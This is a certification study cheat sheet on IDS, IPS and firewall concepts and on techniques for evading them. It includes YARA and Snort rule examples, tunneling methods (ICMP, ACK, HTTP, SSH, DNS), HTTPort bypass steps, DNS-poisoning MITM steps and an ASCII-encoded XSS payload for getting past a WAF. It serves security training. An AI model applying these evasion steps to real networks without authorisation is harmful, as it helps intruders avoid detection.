# CEH Module 12 — Evading IDS, Firewalls, and Honeypots: Detailed Methodology Cheat Sheet

Source: Module_12_Evading_IDS_Firewalls_and_Honeypots.pdf
Module: Evading IDS, Firewalls, and Honeypots (Module 12 of CEH v12/AI-enhanced edition)

---

## 1. IDS, IPS, AND FIREWALL CONCEPTS

### 1.1 Intrusion Detection System (IDS)
An IDS is security software/hardware used to monitor, detect, and protect networks or systems from malicious activities; alerts security personnel immediately upon detecting intrusions. Monitors inbound/outbound traffic continuously; checks traffic for signatures matching known intrusion patterns and raises an alarm on match.

**Main Functions of IDS:**
- Gathers and analyzes information from within a computer/network to identify possible security policy violations (unauthorized access, misuse)
- Referred to as a "packet sniffer" — intercepts packets traveling via communication media/protocols (usually TCP/IP)
- Packets are analyzed after capture
- Evaluates traffic for suspected intrusions and raises an alarm

**Where IDS Resides in the Network:**
- Common placement: near the firewall
- Placed outside/inside the firewall to monitor suspicious traffic from outside/inside
- Inside: ideal near a DMZ; best practice = layered defense (one IDS in front of firewall, one behind in the network)
- Before deploying: analyze network topology, understand traffic flow, identify critical components/targets

**How an IDS Works:**
1. Sensors detect malicious signatures in data packets; advanced IDS include behavioral activity detection
2. If signature matches, IDS performs predefined actions (terminate connection, block IP, drop packet, raise alarm)
3. When signature matches, anomaly detection is skipped; otherwise sensor analyzes traffic patterns for anomaly
4. When packet passes all tests, IDS forwards it to the network

### 1.2 Intrusion Prevention System (IPS)
IPS = active IDS; detects AND prevents intrusions. Continuous monitoring system, sits behind firewalls as additional layer. Placed inline between source and destination to actively analyze traffic and make automated decisions.

**IPS Actions:**
- Generate alerts on abnormal traffic
- Continuously record real-time logs of network activities
- Block and filter malicious traffic
- Detect and eliminate threats quickly (inline placement)
- Identify threats accurately without false positives

**IPS Classification:** Host-based IPS, Network-based IPS

**Advantages of IPS over IDS:**
- IPS can block and drop illegal packets (IDS cannot)
- IPS monitors activities in a single organization
- IPS prevents direct attacks by controlling network traffic volume

### 1.3 How an IDS Detects an Intrusion (3 Methods)

| Method | Description |
|--------|-------------|
| **Signature Recognition** (misuse detection) | Identifies events indicating system/network abuse. Creates models of possible intrusions, compares with incoming events. Only attacks should match the model; otherwise false alarms. Detects known attacks. Innocuous packets with same signature trigger false positives. Large signature database needed; more signatures = more detection but more performance impact. New virus variants (e.g., URSNIF, VIRLOCK) need multiple signatures. Changing a single bit in attack strings invalidates signatures. |
| **Anomaly Detection** ("not-use" detection) | Database of anomalies. Anomaly = event outside tolerance threshold of normal traffic. Any deviation from regular use = attack. Based on fixed behavioral characteristics of users/components. Most challenging step: establishing model of normal use. Traditional method keeps essential data for checking variations; network traffic unpredictability makes models imprecise. Models should check specific networks. |
| **Protocol Anomaly Detection** | Analyzes network traffic for deviations from established protocol standards/expected behavior. Assumes protocols have defined rules/structures/behavioral patterns. Non-conforming traffic = malicious activity or misconfiguration. Working: (1) Baseline behavior — learn expected structure, sequence, timing, content; (2) Anomaly identification — monitor for deviations (unusual packet structures, unexpected sequence orders, abnormal response times, protocol violations); (3) Detection rules — define what constitutes an anomaly based on protocol specs and normal behavior. |

### 1.4 General Indications of Intrusions

**File System Intrusions:**
- New unknown files/programs on system
- File permission changes (read-only → write)
- Unexplained modifications in file size, ownership, access permissions
- Rogue suid/sgid files on Linux not matching master list
- Unfamiliar file names in directories (executables with strange/double extensions)
- Missing files
- Unexplained disk space usage/depletion
- Abnormal system behavior (slow performance, frequent crashes)
- Reduction in available bandwidth (resource consumption)

**Network Intrusions:**
- Sudden increase in bandwidth consumption
- Repeated probes of available services
- Connection requests from IPs outside network range
- Repeated login attempts from remote hosts
- Sudden influx of log data (DoS, bandwidth consumption, DDoS indicators)
- Unexpected changes in network configurations or firewall rules
- Unexpected system crashes/performance degradation
- Unusual outbound connections/traffic to malicious domains

**System Intrusions:**
- Sudden changes in logs (short/incomplete logs)
- Unusually slow system performance
- Missing logs or logs with incorrect permissions/ownership
- Modifications to system software and configuration files
- Unusual graphic displays or text messages
- Gaps in system accounting
- System crashes or reboots
- Unfamiliar processes
- Alerts from IDS/antivirus software
- Installation of unauthorized software/applications
- Artifacts: shell history files, temporary files, attacker tool remnants

### 1.5 Types of IDS

| Type | Description |
|------|-------------|
| **Network-Based IDS (NIDS)** | Checks every packet entering the network for anomalies/incorrect data. Captures and inspects all traffic. Generates alerts at IP or application level. More distributed than HIDS. Identifies anomalies at router and host levels. Audits data packet info, logs malicious packets, assigns threat level. Black box in promiscuous mode listening for intrusion patterns. Detects DoS attacks, port scans, break-in attempts. |
| **Host-Based IDS (HIDS)** | Analyzes each system's behavior. Installed on desktop PC to server. More versatile than NIDS. Detects unauthorized insider activity and unauthorized file modification. Focuses on changing aspects of local systems. Platform-centric (greater focus on Windows; also UNIX). Audits events on specific host. High overhead; not very common. |

### 1.6 Types of IDS Alerts

| Alert Type | Description |
|------------|-------------|
| **True Positive** (Attack - Alert) | Event triggers alarm; IDS reacts as if real attack in progress. May be actual attack or drill. |
| **False Positive** (No attack - Alert) | Event triggers alarm when no actual attack. IDS treats regular activity as attack. Makes users insensitive to alarms. |
| **False Negative** (Attack - No Alert) | IDS fails to react to actual attack event. Most dangerous failure. |
| **True Negative** (No attack - No Alert) | IDS identifies acceptable behavior as acceptable. Not harmful; IDS performs as expected. |

### 1.7 Firewall
A firewall = software/hardware system at network gateway protecting private network resources from unauthorized access by users on other networks. Placed at junction/gateway between two networks (private and public). Examines all messages entering/leaving intranet, blocks those not meeting security criteria. Concerned with traffic type or source/destination addresses and ports. Filters packets at network level working with router. Always install firewalls away from rest of network.

**Firewall Functions:**
- Intrusion detection mechanism designed by organization's security policy
- Can restrict incoming traffic to POP/SMTP, enable email access; block specific email services to avoid spam
- Can check inbound traffic at a "checkpoint" (security audit); act as active "phone tap" for modem dial-in attempts
- Firewall logs notify administrator of all access attempts to services
- Verifies incoming/outgoing traffic against rules; acts as router to move data between networks
- Identifies all login attempts for auditing; alarm triggered on unauthorized login
- Filters packets based on address and traffic type; recognizes source/destination addresses and port numbers; identifies traffic types during protocol filtering; identifies state and attributes of data packets

### 1.8 Firewall Architecture

| Element | Description |
|---------|-------------|
| **Bastion Host** | Designed to defend network against attacks; mediator between inside/outside networks. Traffic passes through firewall. Two interfaces: public (directly connected to Internet), private (connected to intranet). |
| **Screened Subnet (DMZ)** | Protected network with two- or three-homed firewall behind screening firewall. Three-homed: interface 1 to Internet, interface 2 to DMZ, interface 3 to intranet. DMZ responds to public requests; no hosts accessed by private network. Internet users cannot access private zone. Advantage: public requests answered without traffic into intranet. Disadvantage: if compromised, both DMZ and intranet compromised. Safer: multiple firewalls separating Internet from DMZ, DMZ from intranet. |
| **Multi-homed Firewall** | Node with multiple NICs connecting to two or more networks. Connects each interface to separate network segments logically and physically. More than three interfaces for subdividing systems based on security objectives. Deeper protection model: back-to-back firewall. |

### 1.9 Demilitarized Zone (DMZ)
Neutral zone between internal network and untrusted external network; prevents outsider access to private data. Buffer between secure internal network and insecure Internet. Created using firewall with 3+ network interfaces (internal trusted, DMZ, external untrusted). Services for external users (email, web, FTP) placed in DMZ. Web servers communicating with database servers cannot reside in DMZ (would give outside users direct access to sensitive info).

### 1.10 Types of Firewalls Based on Configuration

| Type | Description | Examples |
|------|-------------|----------|
| **Network-based Firewall** | Dedicated device on network perimeter. Packet filtering; reads packet header (source/destination addresses), compares with rules. Functions on individual system or network using single interface. Expensive, difficult to implement/upgrade. | Cisco ASA, FortiGate |
| **Host-based Firewall** | Sits between application and OS networking components. For home/mobile users. Easy to install on PC/notebook/workgroup server. Protects from unauthorized access, Trojans, email worms. Privacy controls, web filtering. Implants in application/network path; analyzes data flow against rule set. Intercepts all network requests to computer. Consumes system resources; reduces speed. | Norton, McAfee, Kaspersky |

### 1.11 Types of Firewalls Based on Working Mechanism

| Technology | OSI Layer |
|------------|-----------|
| Packet Filtering | Network / Data Link |
| Circuit-Level Gateways | Session / Transport |
| Application-Level Firewall | Application / Presentation |
| Stateful Multilayer Inspection | Network / Transport |
| Application Proxies | Application |
| Network Address Translation (NAT) | Network |
| Virtual Private Network (VPN) | Application / Presentation / Session / Transport / Network |

**Packet Filtering Firewall:** Each packet compared with criteria before forwarding. Works at internet layer (TCP/IP) or network layer (OSI). Criteria: source/destination IP, source/destination TCP/UDP port, TCP flag bits (SYN, ACK), protocol, direction, interface.

**Circuit-Level Gateway Firewall:** Works at session layer (OSI) or transport layer (TCP/IP). Forwards data between networks without verification; blocks incoming packets from host but allows traffic through itself. Traffic appears to originate from gateway. Monitors requests to create sessions; checks TCP handshake. Allows/prevents data streams; does not filter individual packets. Inexpensive; hides private network info.

**Application-Level Firewall:** Filters at application layer. Incoming/outgoing traffic restricted to services supported by proxy; all others denied. Examines traffic and filters application-specific commands (HTTP: post/get). Can inspect/find/verify malicious traffic missed by stateful inspection. Modes: active (examines all requests against known vulnerabilities like SQL injection, parameter/cookie tampering, XSS) and passive (checks requests but does not actively reject).

**Stateful Multilayer Inspection Firewall:** Combines packet filtering, circuit-level gateways, application-level firewalls. Filters at network layer to determine if session packets legitimate; evaluates packet contents at application layer. Deep packet inspection. Remembers packets that passed earlier; makes decisions about future packets accordingly. Cisco PIX firewalls are stateful. Tracks and logs slots/translations.

**Application Proxy:** Works as proxy server; filters connections for specific services/protocols. FTP proxy allows only FTP traffic. Interface between user workstation and Internet; correlates with gateway server; separates enterprise network from Internet. Transparent to user. Advantages: logging, caching (reduces network load), user-level authentication, protects weak IP implementations. Disadvantages: lag behind non-proxy services; each service may use different servers; may require client/application/procedure changes.

**NAT:** Separates IP addresses into two sets (internal/external). Hides internal network layout; forces connections through choke point. Modifies source address when internal machine sends to external; modifies destination address when external sends to internal. Can change source/destination port numbers. Limits public IP addresses. Acts as firewall filtering (allows only connections originating internally). Schemes: 1:1 static mapping, dynamic allocation without port modification, fixed mapping with port mapping, dynamic allocation of external host+port pair.

**VPN Firewall:** Provides secure access to private network through Internet. Encapsulation and encryption. Encrypts traffic, checks integrity, encapsulates new packets, checks integrity, decrypts traffic. Hides all traffic, ensures encryption, protects from snooping; provides remote access. Vulnerable to attack on destination network.

**Next-Generation Firewalls (NGFWs):** Sophisticated solutions performing traditional firewall functions + deep packet inspection, application awareness/control, integrated IPS, cloud-based threat intelligence. Examines traffic at various OSI layers; scrutinizes payloads, monitors applications, identifies unusual traffic patterns. Consolidates multiple security functions. Advantages: integrated security (IPS, antimalware, content filtering), detailed visibility, detects zero-day/ransomware/APTs. Disadvantages: expensive, complex to configure/manage, latency from DPI.

### 1.12 Firewall Limitations
- Restricts access to valuable services (FTP, Telnet, NIS)
- Cannot prevent internal attacks (backdoor, disgruntled employee)
- Focuses security at single point; other systems prone to attack
- Bottleneck if all connections pass through firewall
- Cannot protect from social engineering/data-driven attacks (malicious links/emails)
- Cannot protect from already-infected external devices (laptops, phones, drives)
- Cannot adequately protect from all zero-day viruses
- Cannot help if network design/configuration is faulty
- Not alternative to antivirus/antimalware
- Does not block attacks from higher protocol stack levels
- Does not prevent attacks from common ports/applications
- Does not prevent attacks from dial-in connections
- Unable to understand tunneled traffic

---

## 2. IDS, IPS, AND FIREWALL SOLUTIONS

### 2.1 Intrusion Detection using YARA Rules
YARA = malware research tool for detecting/classifying malware through rule-based approach. Multi-platform (Windows, macOS, Linux). Analysts create "rules" (text/binary patterns) describing malware families. Rule = Boolean expression + strings. Analyzes patterns in files; alerts if harmful. Can examine private databases or malicious binaries across organization. Patterns: hex, plain text, special operators, strings.

**YARA Rule Syntax:** Each rule starts with "rule" + name. Three parts:
- **Metadata:** General info (description, threat_level, in_the_wild)
- **Strings:** Strings to search (hexadecimal, text, regular expressions)
- **Condition:** Boolean expressions determining when result is true

**Example YARA Rule:**
```
rule silent_banker : banker
{
    meta:
        description = "This is just an example"
        threat_level = 3
        in_the_wild = true
    strings:
        $a = {6A 40 68 00 30 00 00 6A 14 8D 91}
        $b = {8D 4D B0 2B C1 83 C0 27 99 6A 4E 59 F7 F9}
        $c = "UVODFRYSIHLNWPEJXQZAKCBGMT"
    condition:
        $a   or   $b or   $c
}
```

**YARA Tools:**
| Tool | Source | Description |
|------|--------|-------------|
| **yarGen** | https://github.com | Generates YARA rules from strings in malware files while removing strings also in goodware. Includes goodware strings and opcode database (ZIP archives). Dependencies: `pip install -r requirements.txt`. Run: `python yarGen.py –help` |
| Vovk | https://github.com | YARA tool |
| Halogen | https://github.com | YARA tool |
| YARA Silly Silly | https://github.com | YARA tool |
| yara-forge | https://github.com | YARA tool |
| YaraRET | https://github.com | YARA tool |

### 2.2 Intrusion Detection Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Snort** | https://www.snort.org | Open-source NIDS; real-time traffic analysis and packet logging on IP networks. Protocol analysis and content searching/matching. Detects buffer overflows, stealth port scans, CGI attacks, SMB probes, OS fingerprinting. Flexible rules language; modular plug-in architecture. Uses: packet sniffer (tcpdump-like), packet logger, NIDS. Uses libpcap (UNIX/Linux) or Winpcap (Windows). |
| **Suricata** | https://suricata.io | Network threat detection engine; real-time IDS, inline IPS, NSM, offline pcap processing. Inspects traffic using rules/signature language; Lua scripting support. YAML/JSON output; integrates with SIEMs, Splunk, Logstash/Elasticsearch, Kibana. |
| Juniper Network's IDP system | https://www.solarwinds.com | IDS tool |
| Samhain HIDS | https://www.la-samhna.de | HIDS tool |
| OSSEC | https://www.ossec.net | IDS tool |
| Zeek | https://zeek.org | IDS tool |
| Cisco Secure IPS | https://www.cisco.com | IDS/IPS tool |

**Snort Rules:**
- Rule header: action, protocol, source/destination IP addresses, source/destination port, CIDR block
- Rule options: alert messages + info about inspected packet part
- Rules: short, precise, single line; two sections (header + options)
- Six default actions: alert, log, pass, drop, reject, sdrop
- Three IP protocols: TCP, UDP, ICMP
- Direction operator: `->` (single direction), `<>` (bidirectional)
- IP addresses: `any`, numeric with CIDR netmask, negation `!`, lists `[1.2.3.4,5.6.7.8]`, ranges with CIDR
- Port numbers: `any`, static, ranges (`:`), negation `!`

**Snort Rule Examples:**
```
log tcp !192.168.1.0/24 any <> 192.168.1.0/24 23
alert tcp !192.168.1.0/24 any -> 192.168.1.0/24 111 (content: "|00 01 86 a5|"; msg: "external mountd access";)
log tcp any -> 192.168.1.0/24 !6000:6010
Log UDP any -> 192.168.1.0/24 1:1024
Log TCP any -> 192.168.1.0/24 :5000
Log TCP any :1024 -> 192.168.1.0/24 400:
```

### 2.3 Intrusion Prevention Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Trellix IPS** | https://www.trellix.com | Detects stealthy botnets, worms, reconnaissance attacks. Aggregates flow data from switches/routers; network-level threat behavior analysis. Discovers/blocks advanced threats on-premises, virtual environments, SDDC, private/public clouds. |
| Check Point Quantum IPS | https://www.checkpoint.com | IPS tool |
| Atomic OSSEC | https://atomicorp.com | IPS tool |
| McAfee Host IPS for Desktops | https://www.mcafee.com | IPS tool |
| Secure IPS (NGIPS) | https://www.cisco.com | IPS tool |
| Palo Alto Advanced Threat Prevention | https://www.paloaltonetworks.com | IPS tool |

### 2.4 Firewall Solutions

**Network-based Firewalls:**
- Cisco Secure Firewall ASA — https://www.cisco.com
- PA-7500 — https://www.paloaltonetworks.com
- FortiGate 7121F — https://www.fortinet.com
- Check Point 28000 Quantum Security Gateway — https://www.checkpoint.com
- Juniper SRX — https://www.juniper.net

**Host-based Firewalls:**
- Microsoft Defender Firewall — https://www.microsoft.com
- ZoneAlarm Pro Firewall — https://www.zonealarm.com
- Comodo Firewall — https://personalfirewall.comodo.com
- Norton Smart Firewall — https://us.norton.com
- McAfee Firewall — https://www.mcafee.com

**Firewalls Based on Working Mechanism:**
- IPFire — https://www.ipfire.org
- pfSense — https://www.pfsense.org
- SonicWall TZ Series — https://www.sonicwall.com
- BIG-IP Advanced Firewall Manager — https://www.f5.com
- Sophos Firewall — https://www.sophos.com
- WatchGuard Firebox — https://www.watchguard.com
- FortiProxy — https://www.fortinet.com
- SonicWall NSa 6700 — https://www.sonicwall.com
- ZYXEL VPN Firewall — https://www.zyxel.com
- DrayTek Vigor2765 — https://www.draytek.com

---

## 3. EVIDING IDS/FIREWALLS — OVERVIEW

### 3.1 IDS/Firewall Evasion Techniques
Bypassing IDS/firewall = manipulating attack sequence to avoid detection using underlying security solution. IDS/firewall operates on predefined rules; attacker with thorough knowledge/skills bypasses defenses using various techniques, tricking security solution without filtering malicious traffic.

**IDS/Firewall Evasion Techniques:**
1. Port Scanning
2. Firewalking
3. Banner Grabbing
4. IP Address Spoofing
5. Source Routing
6. Tiny Fragments
7. Using an IP Address in Place of a URL
8. Using Anonymous Website Surfing Sites
9. Using a Proxy Server
10. ICMP Tunneling
11. ACK Tunneling
12. HTTP Tunneling
13. SSH Tunneling
14. DNS Tunneling
15. Through External Systems
16. Through MITM Attack
17. Through Content
18. Through XSS Attack
19. Through HTML Smuggling
20. Through Windows BITS

### 3.2 IDS/Firewall Identification

**Port Scanning:**
- Identifies open ports and services running on them; first step toward gaining access
- Attacker systematically scans target's ports to identify service versions → find vulnerabilities
- Sends messages to each port one at a time; response indicates whether port is in use
- Some firewalls uniquely identify themselves (e.g., ManageEngine Firewall Analyzer on UDP 514/1514; Forcepoint NGFW on TCP 443/UDP 546)
- IDSs identified using port-scanning (detect presence/configuration of security solutions)
- Snort listens to all network interfaces by default; configurable for specific ports (TCP 80 HTTP, UDP 53 DNS)
- Suricata configurable for specific interfaces/ports with advanced protocol parsing

**Firewalking:**
- Method of collecting info about remote networks behind firewalls; uses TTL values to determine gateway ACL filters and map networks by analyzing IP packet responses
- Probes ACLs on packet filtering routers/firewalls like tracerouting
- Sends TCP/UDP packets into firewall with TTL one hop greater than targeted firewall
- If packet makes it through gateway, forwarded to next hop (TTL = 1), prompts ICMP error "TTL exceeded in transit" at rejection point
- Helps locate firewall; additional probing = fingerprinting and vulnerability identification
- Firewalk application: two phases (network discovery + scanning); comes with Linux distributions; Nmap has firewalk script

**Banner Grabbing:**
- Service announcements provided by services in response to connection requests; carry vendor version info
- Simple fingerprinting method for detecting firewall vendor/firmware version
- Knowing exact firmware/server version helps create payloads exploiting known weaknesses without IDS detection
- Identifies services running on system; info about IDS/configurations of target systems
- Three primary services sending banners: FTP, Telnet, web servers
- Firewall does not block banner grabbing (connection appears legitimate)
- SMTP banner grabbing example: `telnet mail.targetcompany.org 25`
- Syntax: `[service name] [service running] [port number]`

**IP Address Spoofing:**
- Masquerades as trusted sources to evade firewalls/IDS
- Alters source IP address in packet headers to conceal attacker's true identity
- Firewalls/IDS filter packets based on source IP; attackers forge source IP to appear from trusted host
- Modifying IP packet header address tricks destination host into believing packet from reliable source
- Hides true IP; difficult to trace source; bypasses filters based on known malicious sources
- Tools: Hping (creates custom packets with forged IP addresses)
- Example: Host A sends malicious packets to Host B but modifies source IP to match Host C; Host B recognizes C as trusted and accepts packets

**Source Routing:**
- Sender designates route via less-secured, less-monitored, or alternative network segments where IDS/firewall partially/not installed
- Reduces chances of triggering IDS alerts and logging access attempts
- Each router examines destination IP and chooses next hop; in source routing, sender makes some/all decisions
- **Loose source routing:** sender specifies one or more stages packet must go through
- **Strict source routing:** sender specifies exact route packet must go through

**Tiny Fragments:**
- Attacker creates tiny fragments of outgoing packets, forcing TCP header info into next fragment
- Makes it difficult for IDS to reassemble entire traffic stream needed for effective malicious pattern detection
- IDS filter rules specifying patterns won't match fragmented packets (broken header info)
- Attack succeeds if filtering router examines only first fragment and allows others through
- Used to avoid user-defined filtering rules; works when firewall checks only TCP header info

**Bypass Blocked Sites Using IP Address in Place of URL:**
- Type blocked website's IP address directly in browser address bar instead of domain name
- Example: access Facebook via IP instead of domain
- Use Host2ip to find IP of blocked website
- Fails if blocking software tracks IP address sent to web server

**Bypass Blocked Sites Using Anonymous Website Surfing Sites:**
- Browse Internet anonymously and unblock blocked sites; evade firewall restrictions
- Surf restricted sites anonymously without revealing IP
- Some provide options to encrypt website URLs
- Proxy servers hide actual IP and show another IP

**Anonymous Web-Surfing Sites / Online Anonymizers:**
- https://anonymize.com (Anonymize VPN — routes traffic through encrypted tunnel; masks real IP)
- https://2ip.io/anonim
- https://www.kproxy.com
- https://zendproxy.com
- https://proxify.com
- https://www.proxysite.com
- http://anonymouse.org
- https://proxyscrape.com

**Bypass IDS/Firewall Using a Proxy Server:**
1. Find appropriate proxy server
2. Windows: Control Panel → Network and Internet → Internet Options → Connections tab → LAN settings
3. Check "Use a proxy server for your LAN"
4. Address box: type proxy server IP
5. Port box: type proxy port (default 8080)
6. Check "Bypass proxy server for local addresses" if not using proxy for local network
7. Click OK (LAN Settings), click OK (Internet Options)

---

## 4. TUNNELING TECHNIQUES

### 4.1 ICMP Tunneling
ICMP protocol sends error messages to client; required service, often enabled, low security significance. Attacker takes advantage of enabled ICMP to perform ICMP tunneling to send malicious data into target network. ICMP tunnel provides full access to target networks.

- Tunnels backdoor shell in data portion of ICMP Echo packets
- RFC 792 (ICMP operation) does not define data portion content; payload portion arbitrary, not examined by most firewalls/IDS
- Any data can be inserted in ICMP packet payload, including backdoor application
- Administrators keep ICMP open (useful for ping/traceroute)
- Tool: ICMPTX (https://codeberg.org) — execute commands by tunneling inside ICMP echo packet payload

**Steps in ICMP Tunneling:**
1. Attackers install ICMPTX tool on their system
2. Attackers insert malicious client commands/payloads into data portion of ICMP Echo packets; send ICMP packets with embedded payloads through network
3. Firewall/IDS assumes ICMP packets are legitimate traffic, allows them to client without thorough inspection

### 4.2 ACK Tunneling
ACK tunneling bypasses firewalls/IDS by leveraging trusted nature of ACK packets. Traditional packet-filtering firewalls define rules based on SYN packets when establishing TCP communication. Firewalls assume malicious code in SYN packet (initiates connection). After session established, ACK packets acknowledge data receipt. Firewalls/IDS consider ACK traffic legitimate (follows established session). To reduce workload, many firewalls don't filter ACK packets as rigorously as SYN packets. Attackers inject malicious payloads into ACK packets exploiting less scrutiny. Tunneling backdoor through TCP packets with ACK bit set bypasses firewall and potentially evades IDS.

**Steps in ACK Tunneling:**
1. Attacker establishes legitimate TCP connection with target server
2. Using Hping or Nping, attacker crafts ACK packets containing malicious payloads; sends to target leveraging existing session to avoid detection
3. Firewall allows ACK packets without thorough inspection; IDS may overlook (focuses on SYN or other traffic)

### 4.3 HTTP Tunneling
HTTP tunneling allows various Internet tasks despite IDS/firewall restrictions. Implemented if target company has public web server with port 80 unfiltered by firewall. Attacker encapsulates data inside HTTP traffic (port 80). Many firewalls/IDS do not examine HTTP packet payload to confirm legitimacy. Possible to tunnel traffic via TCP port 80.

**Tools:** Chisel (https://github.com), HTTPort, HTTHost, Tunna

**Why HTTP Tunneling?**
- Restricted connectivity through firewall/proxy; applications lack native communications support
- Blocking of TCP/IP ports, traffic from outside, protocols except common ones
- Surfing blocked websites
- Posting anonymously by hiding IP
- Using chatting (ICQ, IRC), instant messengers, games, browsers
- Sharing confidential resources over HTTP securely
- Downloading files with filtered extensions/malicious code

**Example:** Firewall restricts all ports except 80 and 443; user wants FTP. HTTP tunneling enables FTP via HTTP. Creates bidirectional virtual data connection tunneled in HTTP traffic. FTP client software performs protocol encapsulation (enclosing data packets of SOAP/JRMP within HTTP packets on local port 80). Packets sent through firewall/proxy as normal Internet traffic to HTTP tunneling server outside network. Server unwraps FTP data, redirects to remote FTP server.

**HTTPort and HTTHost (https://www.targeted.org):**
- HTTPort bypasses HTTP proxy blocking Internet access (email, IM, P2P, ICQ, News, FTP, IRC)
- Internet software configured to connect to local PC as if required remote server; HTTPort intercepts connection, runs through tunnel through proxy
- Works on proxies, IDSes, firewalls allowing HTTP traffic
- Two modes:
  - **SSL/CONNECT mode:** HTTPort makes tunnel through proxy by itself; proxy must support CONNECT HTTP (often disabled by default); faster but no encryption, proxy tracks actions
  - **Remote host method:** tunnels through any proxy; uses HTTHost (special server software installed outside proxy-blocked network); HTTPort sends HTTP requests to HTTHost; proxy responds as if user surfing website; HTTHost performs tunneling, communicates with target servers; slower but works in most cases, strong data encryption

**Steps to Bypass Firewall Restrictions using HTTPort and HTTHost:**
1. Disable IIS Admin Service and World Wide Web Publishing Service on attacker's system
2. Run HTTHost tool, keep default settings, enter personal password, check "Revalidate DNS names" and "Log connections," click "Apply"
3. Check Application log tab for "Listener: listening at [IP address]:90" (HTTHost running)
4. Keep HTTHost running; access/log into system with public web server (port 80) in target network
5. Turn on Windows Defender Firewall; create outbound rule blocking traffic on port 21
6. Run HTTPort; Proxy tab: enter Hostname/IP of machine running HTTHost, port 90, password
7. Port Mapping tab: Add, create new mapping for target system
8. Return to proxy tab, click Start; HTTPort intercepts FTP request to localhost, tunnels through
9. Open command prompt, run `ftp 127.0.0.1`, provide credentials; connection established despite firewall outbound rule

### 4.4 SSH Tunneling
SSH protocol tunneling sends unencrypted network traffic through SSH tunnel. Example: transfer files on unencrypted FTP blocked on target IDS/firewall; unencrypted data sent over encrypted SSH protocol. Attackers connect to external SSH servers, create SSH tunnels to port 80 on remote server, bypass restrictions.

**OpenSSH** (OpenBSD Secure Shell): set of programs providing encrypted communication sessions over computer network using SSH protocol. Encrypts and tunnels all traffic from local to remote machine to avoid perimeter security detection.

**Example:**
```
ssh –f user@certifiedhacker.com –L 5000:certifiedhacker.com:25 –N
```
- `-f` = background mode
- `user@certifiedhacker.com` = username and server logging into
- `–L 5000:certifiedhacker.com:25` = local-port:host:remote-port
- `-N` = do not execute command on remote system

**Bitvise SSH Server/client (https://www.bitvise.com):** secure remote login for Windows; encrypts data during transmission. SSH TCP/IP tunneling feature; secure file depository using SFTP.

**Local Port Forwarding:** redirect local port to remote port through SSH tunnel; access remote services as if running locally. Steps:
1. Launch Bitvise SSH Client; configure SSH Connection (target SSH server IP, port 22, credentials)
2. C2S → Add → configure local port forwarding: Type: Local, Listen Interface: 127.0.0.1, Listen Port: [local port], Destination Host: [internal server], Destination Port: [targeted service port]
3. Click Login
4. Access service: browser → http://localhost:8080 (traffic tunneled to remote service)

**Remote Port Forwarding:** expose local service to remote network by forwarding to local port. Steps:
1. Launch Bitvise SSH Client; configure SSH Connection
2. C2S → Add → remote port forwarding: Type: Remote, Listen Interface: 0.0.0.0, Listen Port: [remote port], Destination Host: localhost, Destination Port: [local service port]
3. Click Login
4. Access from remote machine: http://remote-server-ip:8080

**Dynamic Port Forwarding:** create SOCKS proxy through SSH tunnel; routes any network traffic; flexible; accesses unauthorized services without detection. Steps:
1. Launch Bitvise SSH Client; configure SSH Connection
2. C2S → Add → dynamic port forwarding: Type: Dynamic, Listen Interface: 127.0.0.1, Listen Port: [any local port]
3. Click Login
4. Configure browser/apps to use SOCKS proxy at localhost:1080

### 4.5 DNS Tunneling
DNS tunneling bypasses firewalls and IDS by leveraging trusted nature of DNS traffic. DNS uses UDP, 255-byte limit on outbound queries, allows only alphanumeric characters and hyphens — suitable for covert communication due to small size. Attackers embed corrupt/malicious data into DNS protocol packets; data split into chunks and encoded within DNS queries/responses; data exfiltration without detection. DNSSEC cannot detect abnormalities (data covertly embedded within legitimate DNS traffic).

**Tools:** iodine, dnscat2

**iodine (https://code.kryo.se):** tunnels IPv4 data through DNS server; used when Internet access firewalled but DNS queries permitted. Two executables: iodine (server) and iodine (client).
- **Iodined (server):** runs on server with public IP; responds to DNS queries; decodes client data, accesses Internet on client's behalf, encodes responses into DNS replies
- **Iodine (client):** runs on client device; intercepts outgoing Internet traffic; encodes in DNS queries sent to iodined server

---

## 5. ADDITIONAL EVASION TECHNIQUES

### 5.1 Bypassing IDS/Firewall Through External Systems
Attackers bypass firewall/IDS on target networks from external system that can access internal network (employee home machine, remote admin machine, company network machine at different location).

**Steps:**
1. Legitimate user works with external system to access corporate network
2. Attacker sniffs user traffic, steals session ID and cookies
3. Attacker accesses corporate network bypassing firewall/IDS; gets Windows ID of running Mozilla process on user's system
4. Attacker issues OpenURL() command to found window
5. User's web browser redirected to attacker's web server
6. Malicious code embedded in attacker's webpage downloaded and executed on user's machine

### 5.2 Bypassing IDS/Firewall Through MITM Attacks
Security administrators focus on external/internal bypass but ignore MITM attacks on DNS servers. Attackers use DNS servers and routing techniques to bypass firewall/IDS restrictions; take over corporate DNS server or spoof DNS responses.

**Steps:**
1. Attacker performs DNS server poisoning, corrupting DNS cache with false information
2. User A requests www.certifiedhacker.com from corporate DNS server
3. Corporate DNS server sends attacker's IP address (127.22.16.64)
4. User A accesses attacker's malicious server
5. Attacker connects to real host, tunnels user's HTTP traffic (appears legitimate to firewall/IDS)
6. Malicious code embedded in attacker's webpage downloaded and executed on user's machine, bypassing firewall/IDS detection

### 5.3 Bypassing IDS/Firewall Through Content
Attacker sends content containing malicious code to user, tricks into opening it so malicious code executes. Uses steganography or obfuscation to hide malicious code within legitimate files. Malicious code designed to evade IDS detection and bypass firewall rules. Examples: email with malicious executable or Microsoft Office document with macro bypass exploit; target WWW/FTP servers, embed Trojan horse files as software installation files, mobile phone software.

**Commonly used file formats for carrying malicious content:**
- EXE, COM, BAT, PS, PDF, CDR (Corel Draw)
- DVB, DWG (AutoCAD)
- SMM (AMI Pro)
- DOC, DOT, CNV, ASD (MS Word)
- XLS, XLB, XLT (MS Excel)
- ADP, MDA, MDB, MDE, MDN, MDZ (MS Access)
- VSD (Visio)
- MPP, MPT (MS Project)
- PPT, PPS, POT (MS PowerPoint)
- MSG, OTM (MS Outlook)

### 5.4 Bypassing IDS/WAF Using XSS Attack
XSS exploits vulnerabilities in processing end-user input parameters and server responses in web application. Attackers inject malicious HTML code into victim website to bypass IDS/WAF.

**Using ASCII Values:**
- Attackers use ASCII characters to bypass IDS/WAF
- WAF filters escape single quotes, double magic quotes
- Convert XSS payload to ASCII values; JavaScript converts ASCII back to original characters
- Use online websites to convert XSS payload to ASCII; or Hackbar Mozilla addon
- Example: XSS Payload `alert("XSS")` → ASCII: `String.fromCharCode(97, 108, 101, 114, 116, 40, 34, 88, 83, 83, 34, 41)`
